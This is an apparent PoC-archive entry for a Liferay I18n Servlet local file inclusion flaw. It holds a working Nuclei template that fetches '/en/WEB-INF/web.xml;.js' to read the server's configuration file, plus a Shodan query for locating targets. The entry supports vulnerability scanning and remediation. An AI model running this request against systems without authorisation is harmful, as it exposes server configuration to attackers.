---
title: 'liferay-resource-leak: Liferay - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: liferay
product: Liferay
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/j2ee/liferay-resource-leak.yaml
biupoc_url: https://poc.biu.life/ti/ucWSVCdLYm0dAVuzQ1USvkZ0hzOYgMpdXAH6olOI4lpzvowlRW4XYO_vwMMkeoJxqQUrPGm-nOnTZcm7uod75SmL9YSN6Qud1A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/j2ee/liferay-resource-leak.yaml
- https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/liferay/
- https://s4e.io/tools/liferay-local-file-inclusion
---

# liferay-resource-leak: Liferay - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ucWSVCdLYm0dAVuzQ1USvkZ0hzOYgMpdXAH6olOI4lpzvowlRW4XYO_vwMMkeoJxqQUrPGm-nOnTZcm7uod75SmL9YSN6Qud1A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Liferay
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Liferay is vulnerable to local file inclusion in the I18n Servlet because it leaks information via sending an HTTP request to /[language]/[resource];.js (also .jsp works).

## PoC

```yaml
id: liferay-resource-leak

info:
  name: Liferay - Local File Inclusion
  author: DhiyaneshDk
  severity: high
  description: |
    Liferay is vulnerable to local file inclusion in the I18n Servlet because it leaks information via sending an HTTP request to /[language]/[resource];.js (also .jsp works).
  remediation: Update Liferay to the latest version
  reference:
    - https://github.com/ilmila/J2EEScan/blob/master/src/main/java/burp/j2ee/issues/impl/LiferayI18nServletResourceLeaks.java
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:liferay:liferay_portal:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Liferay"
    product: liferay_portal
    vendor: liferay
  tags: liferay,lfi,j2ee,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/en/WEB-INF/web.xml;.js"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<web-app id="
          - "<?xml"
        condition: and

      - type: word
        part: header
        words:
          - "application/xml"

      - type: status
        status:
          - 200
# digest: 490a0046304402204659724597231ac5146ffbb5e2adbeafb6682cfc9fad47ef011e19ed2c1871e802201820b049829b8ac64c10ca5568bbee68059e518cd948f9ad01e75bec44c4a629:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_liferay-resource-leak-liferay-local-file-inclusion.yaml`](../../pocs/2025/2025_liferay-resource-leak-liferay-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/j2ee/liferay-resource-leak.yaml
- https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/liferay/
- https://s4e.io/tools/liferay-local-file-inclusion
